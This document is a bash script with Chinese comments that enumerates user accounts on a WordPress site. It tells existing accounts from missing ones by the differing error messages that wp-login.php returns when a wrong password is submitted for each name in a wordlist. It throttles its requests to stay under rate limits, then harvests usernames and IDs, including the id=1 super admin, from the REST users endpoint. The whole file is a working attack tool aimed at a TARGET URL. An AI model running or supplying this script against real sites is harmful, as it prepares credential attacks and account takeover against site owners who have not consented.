#!/usr/bin/env bash
# WordPress 用户名枚举：wp-login.php 报错文案差分 + REST /wp/v2/users 交叉确认
# 前置：目标为 WordPress（/wp-login.php 200 且含 log/pwd/testcookie 表单），无验证码
# 用法：bash wp_login_user_enum.sh https://TARGET names.txt
set -u
BASE="${1:-https://TARGET}"
LIST="${2:-names.txt}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36'
JAR="$(mktemp)"

# 0) 指纹 + 建 testcookie 会话（不带 testcookie 会得到 "Cookies are blocked" 假象）
curl -sS -k -c "$JAR" -A "$UA" "$BASE/wp-login.php" -o login.html -w '[GET wp-login] %{http_code} %{size_download}B\n'
grep -q 'name="log"' login.html || { echo "[-] 不是默认 WP 登录页（可能有自定义登录/WAF）"; }

# 1) 基线：一个必然不存在的用户名
NOUSER="zz_nouser_$(date +%s)"
curl -sS -k -b "$JAR" -c "$JAR" -A "$UA" -X POST "$BASE/wp-login.php" \
  --data-urlencode "log=$NOUSER" --data-urlencode "pwd=WrongPass!123" \
  -d 'testcookie=1&wp-submit=Log+In' -o base.html -w '[POST baseline] %{http_code} %{size_download}B\n'
echo "[base] $(grep -oP '(?<=<div id="login_error">).*?(?=</div>)' base.html | head -1)"

# 2) 逐条判定：文案里出现“密码不正确 / incorrect password”= 账号存在
#    出现“未在本站点注册 / not registered”= 不存在
while IFS= read -r u; do
  [ -z "$u" ] && continue
  r=$(curl -sS -k -b "$JAR" -c "$JAR" -A "$UA" -X POST "$BASE/wp-login.php" \
        --data-urlencode "log=$u" --data-urlencode "pwd=WrongPass!123" \
        -d 'testcookie=1&wp-submit=Log+In')
  if echo "$r" | grep -qE '密码不正确|incorrect_password|指定的密码不正确'; then
    echo "EXISTS   $u"
  elif echo "$r" | grep -qE '未在本站点注册|invalid_username|not registered'; then
    echo "ABSENT   $u"
  else
    echo "UNKNOWN  $u   # 文案被插件/语言包改写或触发限速，人工看回显"
  fi
  sleep 0.8
done < "$LIST"

# 3) 交叉确认（REST 未受限时会直接给 slug / id=1 超管）
curl -sS -k -A "$UA" -D rest.h "$BASE/wp-json/wp/v2/users?per_page=100&page=1" -o users.json \
  -w '[REST users] %{http_code} %{size_download}B\n'
grep -i '^x-wp-total' rest.h
python3 - <<'PY'
import json
try:
    d=json.load(open('users.json'))
    for x in d: print("  id=%-6s slug=%-20s name=%s"%(x.get('id'),x.get('slug'),x.get('name')))
    print("  count=",len(d))
except Exception as e:
    print("  [-] REST 未开放或被过滤:",e)
PY
rm -f "$JAR"
